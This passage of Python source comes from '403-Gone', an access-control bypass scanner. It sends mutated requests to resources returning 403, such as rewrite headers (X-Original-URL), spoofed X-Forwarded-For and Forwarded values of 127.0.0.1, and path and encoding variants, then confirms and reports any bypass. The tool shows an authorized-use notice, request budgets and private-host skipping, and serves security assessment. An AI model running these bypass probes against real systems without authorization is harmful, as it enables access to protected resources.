    def _calibrate(self, ctx: ScanContext, baseline_resp: HttpResponse) -> None:
        t = ctx.target
        calib = ctx.calib
        calib.baseline_fp = Fingerprint.from_response(baseline_resp)
        calib.baseline_body = baseline_resp.body or b""
        # homepage / root
        root = self.engine.send(t, HttpRequest(method="GET", raw_target="/"))
        if not root.error:
            calib.homepage_fp = Fingerprint.from_response(root)
            calib.homepage_body = root.body or b""
        # parent path
        parent = t.path.rsplit("/", 1)[0] or "/"
        if parent != t.path:
            pr = self.engine.send(t, HttpRequest(method="GET", raw_target=parent))
            if not pr.error:
                calib.parent_fp = Fingerprint.from_response(pr)
                calib.parent_body = pr.body or b""
        # impossible sibling
        prefix = t.path.rsplit("/", 1)[0]
        imposs = prefix + "/403gone-" + rand_token(10)
        ir = self.engine.send(t, HttpRequest(method="GET", raw_target=imposs))
        if not ir.error:
            calib.random_fp = Fingerprint.from_response(ir)
            calib.random_body = ir.body or b""
        calib.analyse()

    def _parent_hypothesis(self, ctx: ScanContext, family: str) -> str:
        best = ""
        best_conf = -1.0
        for h in ctx.hypotheses.hyps.values():
            if family in h.families and h.confidence > best_conf:
                best_conf = h.confidence
                best = h.hid
        return best

    # ---- execute one mutation ------------------------------------------------
    def _execute(self, ctx: ScanContext, mut: Mutation,
                 idx: int = 0, total: int = 0) -> Optional[Evidence]:
        pre_snap = ctx.hypotheses.snapshot()        # genuine BEFORE state
        resp = self.engine.send(ctx.target, mut.request, use_http2=mut.use_http2)
        state, reason, fp, checks, label = classify_transition(ctx, mut, resp)
        rid = ctx.next_rid()
        transition = "403 -> " + (str(resp.status) if not resp.error else "ERR")
        self._progress_probe(idx, total, mut, transition, state, label)
        # adaptive feedback into hypotheses (mutates confidences)
        delta, fb_reason = self._feedback(ctx, mut, state)
        post_snap = ctx.hypotheses.snapshot()       # genuine AFTER state
        parent = self._parent_hypothesis(ctx, mut.family)
        ctx.audit.append(AuditEntry(
            request_id=rid, technique_id=mut.technique_id, family=mut.family,
            mutation=mut.label, status_transition=transition, state=state,
            decision="confirm" if state == STATE_INTERESTING else "record",
            timestamp=time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
            parent_hypothesis=parent,
            pre_state=HypothesisEngine.format_state(pre_snap),
            post_state=HypothesisEngine.format_state(post_snap),
            confidence_delta=HypothesisEngine.diff_states(pre_snap, post_snap),
            rationale=fb_reason or reason))
        ctx.audit_log_sink.append({"technique": mut.technique_id, "family": mut.family,
                                   "mutation": mut.label, "transition": transition,
                                   "state": state, "reason": reason, "label": label})
        if state != STATE_INTERESTING:
            return None
        # candidate: confirm via replay
        replays = self.cfg.replay
        if mut.family in ("path", "encoding", "rewrite"):
            replays = max(replays, REPLAY_HIGH_VALUE)
        self._progress("    " + C.YELLOW + "> candidate" + C.RESET
                       + " (" + mut.label[:48] + ") - confirming with " + str(replays)
                       + " fresh replays...")
        replay_results, stable = confirm_candidate(ctx, mut, fp, replays)
        distinct = (label == SEM_TARGET_LIKE)
        single_variable = ":" not in mut.variable or mut.variable.count("+") == 0
        method_evidence = mut.family == "method" and mut.request.method in (
            "POST", "PUT", "PATCH", "DELETE", "NOT-A-METHOD")
        conf, final_state = confidence_for(
            stable=stable, replays_done=len(replay_results), distinct=distinct,
            single_variable=single_variable, two_step_proven=False,
            method_evidence=method_evidence)
        # replay instability must downgrade, never confirm
        sev = severity_for(ctx, final_state, fp)
        rcol = self._transition_colour(final_state)
        rs = "/".join(str(r.status) for r in replay_results) or "-"
        self._progress("    " + rcol + ">> " + final_state + C.RESET
                       + "  confidence=" + conf + "  severity=" + sev
                       + "  replay=" + rs + ("(stable)" if stable else "(UNSTABLE)"))
        return self._build_evidence(ctx, mut, resp, fp, final_state, conf, sev, reason,
                                    checks, replay_results, [], mut.variable,
                                    semantic_label=label,
                                    hyp_before=HypothesisEngine.format_state(pre_snap),
                                    hyp_after=HypothesisEngine.format_state(post_snap))

    def _feedback(self, ctx: ScanContext, mut: Mutation, state: str) -> Tuple[float, str]:
        if state in (STATE_ROUTING, STATE_PARSER):
            r = "observed parser/routing change on " + mut.family
            ctx.hypotheses.update_for_family(mut.family, +0.05, r)
            return 0.05, r
        if state in (STATE_INTERESTING, STATE_LIKELY, STATE_CONFIRMED):
            r = "observed TARGET_LIKE 2xx on " + mut.family
            ctx.hypotheses.update_for_family(mut.family, +0.15, r)
            return 0.15, r
        if state == STATE_NO_CHANGE:
            ctx.hypotheses.update_for_family(mut.family, -0.01, "no change on " + mut.family)
            return -0.01, "no change on " + mut.family
        return 0.0, ""

    def _build_evidence(self, ctx: ScanContext, mut: Mutation, resp: HttpResponse,
                        fp: Fingerprint, state: str, conf: str, sev: str, reason: str,
                        checks: List[str], replays: List[ReplayResult],
                        causality: List[Dict[str, Any]], minimal: str,
                        two_step: Optional[List[Dict[str, Any]]] = None,
                        semantic_label: str = "", hyp_before: str = "",
                        hyp_after: str = "") -> Evidence:
        t = ctx.target
        tech = TECHNIQUE_BY_ID.get(mut.technique_id)
        fam = mut.family
        if "+" in fam:
            parts = fam.split("+")
            root_cause = "Combination: " + " + ".join(ROOT_CAUSE.get(p, p) for p in parts)
            why = ("The protected resource is reachable only when multiple conditions are combined "
                   "(" + " + ".join(parts) + "); ablation shows the minimal sufficient condition. "
                   + " ".join(WHY_MATTERS.get(p, "") for p in parts))
            tech_name = "Evidence-driven combination (" + fam + ")"
        else:
            root_cause = ROOT_CAUSE.get(fam, fam)
            why = WHY_MATTERS.get(fam, "")
            tech_name = tech.name if tech else mut.technique_id
        limitations = ("403-Gone validated access to the returned representation and did not perform "
                       "any privileged or state-changing operation. ")
        if state == STATE_METHOD_EVIDENCE:
            limitations += ("This is method-behaviour evidence, not proof of a successful "
                            "state-changing action.")
        hb = hyp_before or HypothesisEngine.format_state(ctx.hypotheses.snapshot())
        ha = hyp_after or hb
        # calibration comparison snapshot (what the engine compared the 2xx against)
        calib_cmp = {
            "homepage_status": ctx.calib.homepage_fp.status if ctx.calib.homepage_fp else None,
            "impossible_sibling_status": ctx.calib.random_fp.status if ctx.calib.random_fp else None,
            "spa_fallback": ctx.calib.spa_fallback,
            "custom_404": ctx.calib.custom_404,
            "wildcard_200": ctx.calib.wildcard_200,
        }
        ev = Evidence(
            finding_id=self._new_fid(),
            target=t.url,
            timestamp=time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
            technique_id=mut.technique_id,
            technique_name=tech_name,
            family=fam,
            mutation=mut.label,
            request_method=mut.request.method,
            request_target=(t.scheme + "://" + t.authority + mut.request.raw_target),
            request_headers=redact_headers(mut.request.headers),
            http_version=mut.request.http_version if not mut.use_http2 else "HTTP/2",
            canonical_status=403,
            response_status=resp.status,
            response_headers=redact_headers(resp.headers)[:40],
            response_length=fp.body_length,
            body_hash=fp.body_sha256,
            content_type=fp.content_type,
            title=fp.title,
            redirect_location=fp.location,
            replay_results=[{"status": r.status, "hash": r.body_sha256[:16],
                             "stable": r.stable} for r in replays],
            causality_results=causality,
            minimal_condition=minimal,
            confidence=conf,
            severity=sev,
            state=state,
            reason=reason,
            root_cause=root_cause,
            why_it_matters=why,
            false_positive_checks=checks or ["passed homepage/SPA/soft-404/challenge/deny-page checks"],
            technology_signals=[s.name + " (" + s.confidence + ")" for s in ctx.signals],
            hypothesis_before=hb,
            hypothesis_after=ha,
            research_sources=tech.research_sources() if tech else [],
            reproduction_curl=build_curl(t, mut.request),
            limitations=limitations,
            semantic_label=semantic_label,
            response_timing_ms=round((resp.elapsed or 0.0) * 1000, 1),
            calibration_comparison=calib_cmp,
            safe_poc_raw=build_raw_http(t, mut.request),
        )
        if two_step:
            ev.causality_results = (ev.causality_results or []) + two_step
        return ev

    # ---- rewrite two-step special diagnostic ---------------------------------
    def _run_rewrite(self, ctx: ScanContext) -> List[Evidence]:
        out: List[Evidence] = []
        t = ctx.target
        # root baseline for comparison
        root = self.engine.send(t, HttpRequest(method="GET", raw_target="/"))
        root_fp = Fingerprint.from_response(root) if not root.error else None
        for header in ("X-Original-URL", "X-Rewrite-URL"):
            impossible = (t.path.rsplit("/", 1)[0] or "") + "/403gone-" + rand_token(8)
            probe_req = HttpRequest(method="GET", raw_target="/", headers=[(header, impossible)])
            probe = self.engine.send(t, probe_req)
            two_step: List[Dict[str, Any]] = []
            honoured = False
            if not probe.error and root_fp is not None:
                pfp = Fingerprint.from_response(probe)
                changed = (pfp.status != root_fp.status or pfp.body_sha256 != root_fp.body_sha256)
                honoured = changed
                two_step.append({"step": "A-probe", "header": header, "value": impossible,
                                 "visible_path": "/", "root_status": root_fp.status,
                                 "probe_status": pfp.status, "backend_honours_header": honoured})
            ctx.next_rid()
            ctx.audit_log_sink.append({"technique": "T-REWRITE", "family": "rewrite",
                                       "mutation": header + " probe (impossible target)",
                                       "transition": "backend-honours=" + str(honoured),
                                       "state": STATE_UNTESTED, "reason": "two-step probe"})
            if not honoured:
                ctx.hypotheses.update_for_family("rewrite", -0.1, "header appears ignored")
                continue
            ctx.hypotheses.update_for_family("rewrite", +0.2, "backend honours " + header)
            # Step B: route to blocked path via header
            attack_req = HttpRequest(method="GET", raw_target="/", headers=[(header, t.path_query())])
            attack = self.engine.send(t, attack_req)
            state, reason, fp, checks, label = classify_transition(
                ctx, Mutation("T-REWRITE", "rewrite", header, attack_req, "rewrite"), attack)
            two_step.append({"step": "B-attack", "header": header, "value": t.path_query(),
                             "visible_path": "/", "status": attack.status, "state": state,
                             "semantic_label": label})
            if state != STATE_INTERESTING:
                continue
            replays, stable = confirm_candidate(
                ctx, Mutation("T-REWRITE", "rewrite", header, attack_req, "rewrite"),
                fp, max(self.cfg.replay, REPLAY_HIGH_VALUE))
            conf, final_state = confidence_for(stable=stable, replays_done=len(replays),
                                               distinct=(label == SEM_TARGET_LIKE), single_variable=True,
                                               two_step_proven=True, method_evidence=False)
            sev = severity_for(ctx, final_state, fp)
            mut = Mutation("T-REWRITE", "rewrite",
                           header + ": " + t.path + " (visible path '/')", attack_req, "rewrite",
                           "two-step: backend honours header")
            ev = self._build_evidence(ctx, mut, attack, fp, final_state, conf, sev,
                                      "backend honours " + header + " and routed to the blocked path",
                                      checks, replays, [], "rewrite header only", two_step,
                                      semantic_label=label)
            ev.required_condition = header + " honoured by backend (proven by impossible-target probe)"
            out.append(ev)
        return out

    # ---- mutation generation for selected techniques -------------------------
    def _generate(self, ctx: ScanContext, selection: Selection) -> List[Mutation]:
        t = ctx.target
        setattr(t, "_deep", self.cfg.deep)   # generators consult this for deep-only variants
        muts: List[Mutation] = []
        selected_ids = {tech.technique_id for tech, _, _ in selection.selected}
        if "T-PATH" in selected_ids:
            muts += gen_path(t)
        if "T-ENC" in selected_ids:
            muts += gen_encoding(t)
        if "T-METHOD" in selected_ids:
            muts += gen_method(t, self.cfg.unsafe_methods)
        if "T-IP" in selected_ids:
            muts += gen_ip(t)
        if "T-HOST" in selected_ids:
            muts += gen_host(t)
        if "T-UA" in selected_ids:
            muts += gen_ua(t)
        if "T-ORIGIN" in selected_ids:
            muts += gen_origin(t)
        if "T-REFERER" in selected_ids:
            muts += gen_referer(t)
        if "T-FWD" in selected_ids:
            muts += gen_forwarded(t)
        if "T-VER" in selected_ids:
            muts += gen_version(t, self.cfg.http2)
        if "T-ABSFORM" in selected_ids:
            muts += gen_absform(t)
        if "T-HOP" in selected_ids:
            muts += gen_hopbyhop(t)
        # order by selected technique priority, then dedup
        pri_by_id = {tech.technique_id: p for tech, p, _ in selection.selected}
        muts.sort(key=lambda m: pri_by_id.get(m.technique_id, 0.0), reverse=True)
        seen = set()
        deduped: List[Mutation] = []
        for m in muts:
            k = m.dedup_key()
            if k in seen:
                continue
            seen.add(k)
            deduped.append(m)
        # per-family budget cap (budget 2.0): bound each family's breadth so no single
        # family can cause a request explosion; quick mode tightens it further.
        cap = self.cfg.per_family_cap if not self.cfg.quick else min(self.cfg.per_family_cap, 12)
        capped: List[Mutation] = []
        per_fam: Dict[str, int] = {}
        for m in deduped:
            n = per_fam.get(m.family, 0)
            if n >= cap:
                continue
            per_fam[m.family] = n + 1
            capped.append(m)
        deduped = capped
        # quick mode: also cap overall breadth to the highest-priority techniques
        if self.cfg.quick:
            deduped = deduped[:60]
        return deduped

    # ---- combination engine (evidence-driven, bounded) -----------------------
    def _combine(self, ctx: ScanContext, path_parser_changes: List[Mutation],
                 header_families: List[str]) -> List[Mutation]:
        """Combine ONE evidenced path mutation with each evidenced header family.
        Only runs when a path mutation produced a parser/routing change (evidence)
        and header families showed hypothesis support. Never a Cartesian product."""
        combos: List[Mutation] = []
        if not path_parser_changes or not header_families:
            return combos
        t = ctx.target

        def hdrs_for(fam: str) -> Optional[List[Tuple[str, str]]]:
            if fam == "ip":
                return [("X-Forwarded-For", "127.0.0.1")]
            if fam == "origin":
                return [("Origin", "http://localhost")]
            if fam == "referer":
                return [("Referer", t.origin + t.path)]
            if fam == "forwarded":
                return [("Forwarded", "for=127.0.0.1;host=" + t.host)]
            return None

        # try each captured path-evidence mutation (bounded) with each header family,
        # so a base whose representation actually normalises to the target is reached.
        for base in path_parser_changes[:3]:
            for fam in header_families[:3]:
                hdrs = hdrs_for(fam)
                if not hdrs:
                    continue
                req = HttpRequest(method=base.request.method, raw_target=base.request.raw_target,
                                  headers=list(base.request.headers) + hdrs,
                                  http_version=base.request.http_version)
                combos.append(Mutation("T-COMBO", "path+" + fam,
                                       base.label + " + " + hdrs[0][0],
                                       req, "path+" + fam, "evidence-driven combination"))
        return combos

    def _ablate(self, ctx: ScanContext, combo: Mutation, combo_fp: Fingerprint
                ) -> Tuple[str, List[Dict[str, Any]]]:
        """True causality: for a candidate using several variables, determine for each
        component whether it is SUFFICIENT (reproduces alone), NECESSARY (removing it
        breaks the bypass), CORRELATED (changes the response but neither sufficient nor
        necessary) or INCIDENTAL. Returns (minimal_sufficient_condition, results)."""
        t = ctx.target
        base_status = ctx.calib.baseline_fp.status if ctx.calib.baseline_fp else 403
        base_hash = ctx.calib.baseline_fp.body_sha256 if ctx.calib.baseline_fp else ""
        # enumerate components: the path mutation + each header
        comp_names: List[str] = ["path"]
        headers = list(combo.request.headers)
        for k, v in headers:
            comp_names.append(k)

        def build(include_path: bool, hdr_subset: List[Tuple[str, str]]) -> HttpRequest:
            raw = combo.request.raw_target if include_path else t.path_query()
            return HttpRequest(method=combo.request.method, raw_target=raw,
                               headers=hdr_subset, http_version=combo.request.http_version)

        def reproduces(resp: HttpResponse) -> bool:
            if resp.error:
                return False
            fp = Fingerprint.from_response(resp)
            return fp.status == combo_fp.status and fp.body_sha256 == combo_fp.body_sha256

        def changed(resp: HttpResponse) -> bool:
            if resp.error:
                return False
            fp = Fingerprint.from_response(resp)
            return fp.status != base_status or fp.body_sha256 != base_hash

        results: List[Dict[str, Any]] = []
        sufficient: Dict[str, bool] = {}
        necessary: Dict[str, bool] = {}
        did_change: Dict[str, bool] = {}
        # singles
        for name in comp_names:
            if not ctx.engine.budget.can_spend(t.authority):
                break
            if name == "path":
                req = build(True, [])
            else:
                req = build(False, [(k, v) for k, v in headers if k == name])
            resp = self.engine.send(t, req)
            sufficient[name] = reproduces(resp)
            did_change[name] = changed(resp)
        # leave-one-out (necessity)
        for name in comp_names:
            if not ctx.engine.budget.can_spend(t.authority):
                break
            if name == "path":
                req = build(False, headers)                       # drop path mutation
            else:
                req = build(True, [(k, v) for k, v in headers if k != name])
            resp = self.engine.send(t, req)
            necessary[name] = not reproduces(resp)               # removing it breaks bypass
        # classify
        for name in comp_names:
            if sufficient.get(name):
                cls = "SUFFICIENT"
            elif necessary.get(name):
                cls = "NECESSARY"
            elif did_change.get(name):
                cls = "CORRELATED"
            else:
                cls = "INCIDENTAL"
            results.append({"component": name, "sufficient": bool(sufficient.get(name)),
                            "necessary": bool(necessary.get(name)), "classification": cls})
        # minimal sufficient condition
        suff = [n for n in comp_names if sufficient.get(n)]
        if suff:
            minimal = suff[0] + " alone"
        else:
            nec = [n for n in comp_names if necessary.get(n)]
            minimal = ("all of: " + " + ".join(nec)) if nec else combo.variable
        return minimal, results

    # ---- dedup + root-cause clustering ---------------------------------------
    def _cluster(self, findings: List[Evidence]) -> Tuple[List[Evidence], Dict[str, List[Evidence]]]:
        clusters: Dict[str, List[Evidence]] = {}
        for ev in findings:
            clusters.setdefault(ev.root_cause, []).append(ev)
        primary: List[Evidence] = []
        order = {STATE_CONFIRMED: 5, STATE_LIKELY: 4, STATE_METHOD_EVIDENCE: 3,
                 STATE_TENTATIVE: 2, STATE_INTERESTING: 1}
        for root, group in clusters.items():
            group.sort(key=lambda e: (order.get(e.state, 0),
                                      {CONF_CONFIRMED: 4, CONF_HIGH: 3, CONF_MEDIUM: 2,
                                       CONF_LOW: 1}.get(e.confidence, 0)), reverse=True)
            lead = group[0]
            lead.variants = [g.mutation for g in group[1:]]
            primary.append(lead)
        primary.sort(key=lambda e: (order.get(e.state, 0),
                                    {SEV_CRITICAL: 5, SEV_HIGH: 4, SEV_MEDIUM: 3,
                                     SEV_LOW: 2, SEV_INFO: 1}.get(e.severity, 0)), reverse=True)
        return primary, clusters

    # ---- top-level per-target scan -------------------------------------------
    def scan_target(self, target: Target) -> TargetReport:
        report = TargetReport(target_url=target.url, eligible=False)
        self._progress("")
        self._progress(C.BOLD + "[*] Target: " + C.RESET + target.url)
        if is_private_host(target.host) and not self.cfg.allow_private:
            report.skip_reason = ("SKIPPED - target resolves to a private/loopback/reserved "
                                  "address; use --allow-private to scan it")
            self._progress("    " + C.YELLOW + report.skip_reason + C.RESET)
            return report
        ctx = ScanContext(target=target, cfg=self.cfg, engine=self.engine)
        ctx.semantics = endpoint_semantics(target.path)
        self._progress("    " + C.GREY + "[1/5] eligibility gate (baseline 403 x2 + HEAD)..." + C.RESET)
        eligible, reason, resps = self._baseline_gate(ctx)
        if not eligible:
            report.skip_reason = reason
            self._progress("    " + C.YELLOW + reason + C.RESET)
            return report
        report.eligible = True
        baseline_resp = resps[0]
        report.baseline = Fingerprint.from_response(baseline_resp)
        self._progress("    " + C.GREEN + "[OK]" + C.RESET + " consistent 403 baseline ("
                       + str(report.baseline.body_length) + "B, "
                       + (report.baseline.content_type or "-") + ")")
        self._progress("    " + C.GREY + "[2/5] calibrating (parent / impossible-sibling / root)..." + C.RESET)
        self._calibrate(ctx, baseline_resp)
        self._progress("    " + C.GREY + "[3/5] passive fingerprinting..." + C.RESET)
        ctx.signals = fingerprint_technology(resps + [
            ctx.engine.send(target, HttpRequest(method="OPTIONS", raw_target=target.path_query()))
        ])
        report.signals = ctx.signals
        sig_txt = ", ".join(s.name + "[" + s.confidence.replace("_SIGNAL", "") + "]"
                            for s in ctx.signals) or "UNKNOWN"
        self._progress("    " + C.GREY + "       technology: " + C.RESET + sig_txt)
        ctx.hypotheses.seed(ctx.signals, ctx.calib, ctx.semantics, target)
        selection = select_techniques(ctx)
        report.selection = selection
        self._progress("    " + C.GREY + "[4/5] brain: " + C.RESET
                       + str(len(selection.selected)) + " techniques selected, "
                       + str(len(selection.skipped)) + " skipped")
        top_h = sorted(ctx.hypotheses.hyps.values(), key=lambda h: h.confidence, reverse=True)[:3]
        for h in top_h:
            self._progress("       " + C.CYAN + h.hid + C.RESET + (" %.2f " % h.confidence) + h.statement[:60])
        findings: List[Evidence] = []
        confirmed_families: set = set()
        path_parser_changes: List[Mutation] = []
        mutations = self._generate(ctx, selection)
        self._progress("    " + C.GREY + "[5/5] investigating " + C.RESET
                       + str(len(mutations)) + " mutations (live):")
        total = len(mutations)
        for i, mut in enumerate(mutations, 1):
            if self.engine.breaker_for(target.authority).tripped:
                report.notes.append("circuit breaker tripped; stopping remaining techniques")
                self._progress("    " + C.YELLOW + "circuit breaker tripped - stopping" + C.RESET)
                break
            if not self.engine.budget.can_spend(target.authority):
                report.notes.append("per-target request budget reached; stopping")
                self._progress("    " + C.YELLOW + "request budget reached - stopping" + C.RESET)
                break
            # smart stopping: once a family is confirmed, skip the rest of that family
            if mut.family in confirmed_families and not self.cfg.deep:
                continue
            ev = self._execute(ctx, mut, idx=i, total=total)
            # track path mutations that produced parser/routing evidence (for combos)
            last = ctx.audit_log_sink[-1] if ctx.audit_log_sink else None
            if (last and last.get("family") in ("path", "encoding")
                    and last.get("state") in (STATE_ROUTING, STATE_PARSER)):
                if len(path_parser_changes) < 3:
                    path_parser_changes.append(mut)
            if ev is not None:
                findings.append(ev)
                if ev.state in (STATE_CONFIRMED,):
                    confirmed_families.add(mut.family)
        # rewrite two-step (always, when selected)
        if any(tech.technique_id == "T-REWRITE" for tech, _, _ in selection.selected):
            findings += self._run_rewrite(ctx)
        # evidence-driven combinations (deep mode, or when a path mutation produced
        # parser/routing evidence). Header-family eligibility uses max(confidence, prior)
        # so a family is not excluded merely because many no-change probes decayed it.
        if (self.cfg.deep or path_parser_changes) and self.engine.budget.can_spend(target.authority):
            fam_pri: Dict[str, float] = {}
            for h in ctx.hypotheses.hyps.values():
                for fam in h.families:
                    fam_pri[fam] = max(fam_pri.get(fam, 0.0), h.confidence, h.prior)
            header_fams = [f for f in ("ip", "origin", "referer", "forwarded")
                           if fam_pri.get(f, 0) >= 0.4]
            for combo in self._combine(ctx, path_parser_changes, header_fams):
                if not self.engine.budget.can_spend(target.authority):
                    break
                resp = self.engine.send(target, combo.request)
                state, reason, fp, checks, label = classify_transition(ctx, combo, resp)
                if state != STATE_INTERESTING:
                    continue
                replays, stable = confirm_candidate(ctx, combo, fp, REPLAY_HIGH_VALUE)
                minimal, abl = self._ablate(ctx, combo, fp)
                conf, final_state = confidence_for(
                    stable=stable, replays_done=len(replays), distinct=(label == SEM_TARGET_LIKE),
                    single_variable=("alone" in minimal), two_step_proven=False,
                    method_evidence=False)
                sev = severity_for(ctx, final_state, fp)
                ev = self._build_evidence(
                    ctx, combo, resp, fp, final_state, conf, sev, reason, checks,
                    replays, abl, minimal, semantic_label=label)
                ev.ablation_results = abl
                nec = [c["component"] for c in abl if c.get("necessary")]
                ev.required_condition = (" + ".join(nec) + " (necessary)") if nec else minimal
                findings.append(ev)
        # research-detection: parser differential relevance (deep mode)
        if self.cfg.deep and any(t2.technique_id == "T-SMUGGLE" for t2, _, _ in selection.selected):
            report.notes.append(self._smuggle_note(ctx))
        primary, clusters = self._cluster(findings)
        report.findings = primary
        report.clusters = clusters
        report.hypotheses = list(ctx.hypotheses.hyps.values())
        report.investigations = ctx.audit_log_sink
        report.audit = ctx.audit
        report.requests_sent = ctx._rid
        # live per-target summary
        actionable = [f for f in primary if f.state in
                      (STATE_CONFIRMED, STATE_LIKELY, STATE_METHOD_EVIDENCE, STATE_TENTATIVE)]
        if actionable:
            self._progress("    " + C.RED + C.BOLD + "[done] "
                           + str(len(actionable)) + " actionable finding(s)" + C.RESET
                           + "  (" + ", ".join(sorted({f.state for f in actionable})) + ")"
                           + "  after " + str(ctx._rid) + " requests")
        else:
            # concise, NON-generic reason summary from the observed transitions
            counts: Dict[str, int] = {}
            for e in ctx.audit_log_sink:
                counts[e.get("state", "?")] = counts.get(e.get("state", "?"), 0) + 1
            top = ", ".join("%s x%d" % (k, v) for k, v in
                            sorted(counts.items(), key=lambda x: -x[1])[:4]) or "no probes"
            self._progress("    " + C.GREEN + "[done] no access-control bypass confirmed" + C.RESET
                           + "  after " + str(ctx._rid) + " requests  (transitions: " + top + ")")
        return report

    def _smuggle_note(self, ctx: ScanContext) -> str:
        # count distinct parser/routing divergences observed as research signal
        divergent = sum(1 for e in ctx.audit_log_sink
                        if e.get("state") in (STATE_ROUTING, STATE_PARSER))
        if divergent >= 3:
            ctx.hypotheses.update_for_family("smuggling", +0.1, "multiple parser divergences")
            return ("RESEARCH: multiple frontend/backend parser divergences observed (%d); "
                    "MANUAL INVESTIGATION RECOMMENDED for request-target ambiguity. "
                    "403-Gone does not auto-exploit desynchronisation." % divergent)
        return ("RESEARCH: insufficient parser-divergence evidence for a smuggling hypothesis; "
                "no manual investigation flagged.")

# =============================================================================
# SECTION 22. Banner + authorized-use notice
# =============================================================================
BANNER = r"""
  _  _    ___ _____        ___
 | || |  / _ \___ /  ___  / _ \ ___  _ __   ___
 | || |_| | | ||_ \ |___|| | | / _ \| '_ \ / _ \
 |__   _| |_| |__) |     | |_| | (_) | | | |  __/
    |_|  \___/____/       \___/ \___/|_| |_|\___|

        403-Gone  -  Deep 403 Investigation & Validation Engine
"""


def print_banner(stream: str = "stderr") -> None:
    """Print the 403-Gone logo. Goes to stderr by default so it always shows even when
    structured output is streamed to stdout."""
    out = eprint if stream == "stderr" else sprint
    out(C.CYAN + C.BOLD + BANNER + C.RESET)
    out(C.GREY + "        " + __product__ + " v" + __version__
        + "  |  single-file  |  research-first" + C.RESET)
    deps = []
    deps.append("rich:" + ("yes" if _HAVE_RICH else "no"))
    deps.append("httpx/http2:" + ("yes" if _HAVE_HTTPX else "no"))
    out(C.GREY + "        optional deps -> " + ", ".join(deps) + C.RESET)
    out("")


def print_notice(stream: str = "stderr") -> None:
    out = eprint if stream == "stderr" else sprint
    out(C.YELLOW + "=" * 72 + C.RESET)
    out(C.YELLOW + C.BOLD + " AUTHORIZED USE ONLY" + C.RESET)
    out(C.YELLOW + " 403-Gone is a read-oriented access-control research tool. Use it only"
        + C.RESET)
    out(C.YELLOW + " against systems you are explicitly authorized to assess. It does not"
        + C.RESET)
    out(C.YELLOW + " perform destructive actions, credential attacks, SSRF, or metadata"
        + C.RESET)
    out(C.YELLOW + " access, and never evades rate limits or hides scanning activity."
        + C.RESET)
    out(C.YELLOW + "=" * 72 + C.RESET)
    out("")


# =============================================================================
# SECTION 23. Output engine (terminal / research / markdown / json / csv)
# =============================================================================
_STATE_COLOR = {
    STATE_CONFIRMED: C.RED + C.BOLD,
    STATE_LIKELY: C.RED,
    STATE_METHOD_EVIDENCE: C.MAGENTA,
    STATE_TENTATIVE: C.YELLOW,
    STATE_INTERESTING: C.YELLOW,
    STATE_FP: C.GREY,
    STATE_NO_CHANGE: C.GREY,
    STATE_PARSER: C.BLUE,
    STATE_ROUTING: C.BLUE,
    STATE_AUTH_REDIRECT: C.BLUE,
}
_SEV_COLOR = {
    SEV_CRITICAL: C.RED + C.BOLD, SEV_HIGH: C.RED, SEV_MEDIUM: C.YELLOW,
    SEV_LOW: C.CYAN, SEV_INFO: C.GREY,
}


def _hr(char: str = "-") -> str:
    return C.GREY + (char * 72) + C.RESET


def render_terminal(report: TargetReport, cfg: ScanConfig) -> None:
    sprint(_hr("="))
    sprint(C.BOLD + "Target:      " + C.RESET + report.target_url)
    if not report.eligible:
        sprint(C.YELLOW + "Eligibility: " + C.RESET + report.skip_reason)
        sprint(_hr("="))
        return
    b = report.baseline
    sprint(C.BOLD + "Baseline:    " + C.RESET
           + ("%d %s | %s | %dB | sha=%s"
              % (b.status, b.reason or "", b.content_type or "-", b.body_length,
                 b.body_sha256[:12])))
    sprint(C.BOLD + "Eligibility: " + C.RESET + C.GREEN + "consistent 403 (investigating)" + C.RESET)
    if report.signals:
        sig = ", ".join(s.name + "[" + s.confidence.replace("_SIGNAL", "") + "]"
                        for s in report.signals)
    else:
        sig = "UNKNOWN (no distinctive signals)"
    sprint(C.BOLD + "Technology:  " + C.RESET + sig)
    sprint(C.BOLD + "Requests:    " + C.RESET + str(report.requests_sent))
    sprint("")
    # brain summary
    sprint(C.MAGENTA + C.BOLD + "BRAIN" + C.RESET)
    top_h = sorted(report.hypotheses, key=lambda h: h.confidence, reverse=True)[:4]
    for h in top_h:
        sprint("  " + C.CYAN + h.hid + C.RESET
               + (" (%.2f) " % h.confidence) + h.statement)
    if report.selection:
        picks = ", ".join("%s(%.2f)" % (t.name.split()[0], p)
                          for t, p, _ in report.selection.selected[:6])
        sprint("  " + C.BOLD + "Selected: " + C.RESET + picks)
    sprint("")
    # findings
    actionable = [f for f in report.findings
                  if f.state in (STATE_CONFIRMED, STATE_LIKELY, STATE_METHOD_EVIDENCE,
                                 STATE_TENTATIVE)]
    if not actionable:
        sprint(C.GREEN + "No confirmed or likely access-control bypass found." + C.RESET)
        noted = [f for f in report.findings]
        if noted:
            sprint(C.GREY + "(%d non-actionable observation(s) recorded)" % len(noted) + C.RESET)
        for n in report.notes:
            sprint(C.GREY + "  note: " + n + C.RESET)
        sprint(_hr("="))
        return
    sprint(C.RED + C.BOLD + "FINDINGS (clustered by root cause)" + C.RESET)
    for f in actionable:
        sc = _STATE_COLOR.get(f.state, "")
        vc = _SEV_COLOR.get(f.severity, "")
        sprint(_hr())
        sprint(C.BOLD + "[" + f.finding_id + "] " + C.RESET
               + sc + f.state + C.RESET
               + "  severity=" + vc + f.severity + C.RESET
               + "  confidence=" + f.confidence)
        sprint("  Root cause:  " + f.root_cause)
        sprint("  Technique:   " + f.technique_name + " (" + f.technique_id + ")")
        sprint("  Mutation:    " + f.mutation)
        sprint("  Transition:  403 -> " + str(f.response_status)
               + "  (" + (f.content_type or "-") + ", " + str(f.response_length) + "B, "
               + (f.semantic_label or "?") + ")")
        sprint("  Minimal:     " + (f.minimal_condition or "single mutation"))
        if f.required_condition:
            sprint("  Required:    " + f.required_condition)
        if f.ablation_results:
            abl = ", ".join("%s=%s" % (c.get("component"), c.get("classification"))
                            for c in f.ablation_results)
            sprint("  Causality:   " + abl)
        if f.replay_results:
            rs = "/".join(str(r["status"]) for r in f.replay_results)
            stable = all(r["stable"] for r in f.replay_results)
            sprint("  Replay:      " + rs + ("  (stable)" if stable else "  (UNSTABLE)"))
        if f.hypothesis_before:
            sprint("  Hypotheses:  " + f.hypothesis_before + "  =>  " + (f.hypothesis_after or "-"))
        if f.variants:
            sprint("  Variants:    " + ", ".join(f.variants[:6])
                   + (" ..." if len(f.variants) > 6 else ""))
        sprint("  FP checks:   " + "; ".join(f.false_positive_checks[:3]))
        sprint("  Why:         " + f.why_it_matters)
